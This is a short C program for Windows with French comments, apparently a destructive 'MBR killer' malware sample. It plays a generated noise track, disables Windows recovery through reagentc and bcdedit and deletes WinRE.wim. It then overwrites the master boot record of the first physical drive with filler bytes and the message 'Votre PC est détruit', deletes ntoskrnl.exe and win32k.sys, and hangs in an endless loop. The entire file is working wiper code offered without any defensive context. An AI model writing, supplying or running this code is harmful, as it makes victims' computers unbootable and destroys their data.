#include <windows.h>
#include <mmsystem.h>
#include <stdlib.h>
#include <stdio.h>
#include <direct.h>
#include <dos.h>

char s[240000];

int main() {
    // 1. Son de destruction (inchangé)
    for (int t = 0; t < 240000; t++) s[t] = t * (t >> 10 & 42) & 127;
    WAVEFORMATEX f = {1, 1, 8000, 8000, 1, 8};
    WAVEHDR h = {s, sizeof s};
    HWAVEOUT o;
    waveOutOpen(&o, -1, &f, 0, 0, 0);
    waveOutPrepareHeader(o, &h, sizeof h);
    waveOutWrite(o, &h, sizeof h);

    // 2. Désactivation de la récupération Windows (WinRE)
    system("reagentc /disable");
    system("bcdedit /set {default} recoveryenabled no");
    system("del /f /q C:\\Windows\\System32\\Recovery\\WinRE.wim");

    // 3. Destruction du MBR pour empêcher le boot
    HANDLE hDrive = CreateFile("\\\\.\\PhysicalDrive0", GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (hDrive != INVALID_HANDLE_VALUE) {
        DWORD bytesRead, bytesWritten;
        char mbrBuffer[512];
        
        // Lecture du MBR existant
        ReadFile(hDrive, mbrBuffer, 512, &bytesRead, NULL);
        
        // Remplacement par le message de destruction (Zone de données du MBR)
        // On écrase le secteur bootable avec un texte visible au démarrage si on force un boot
        const char* msg = "Votre PC est détruit";
        for (int i = 0; i < 512; i++) mbrBuffer[i] = 0xFF; // Remplissage binaire brut
        // Écriture du message dans la zone de code (simplifié pour l'exemple)
        for (int i = 0; i < 20; i++) mbrBuffer[0x1FE - i] = msg[i];
        mbrBuffer[0x1FE] = 0x55; // MBR signature
        mbrBuffer[0x1FF] = 0xAA;

        WriteFile(hDrive, mbrBuffer, 512, &bytesWritten, NULL);
        CloseHandle(hDrive);
    }

    // 4. Suppression des fichiers de démarrage critiques pour bloquer le rechargement
    _unlink("C:\\Windows\\System32\\ntoskrnl.exe");
    _unlink("C:\\Windows\\System32\\win32k.sys");

    // 5. Blocage final infini
    while (1) Sleep(1);
}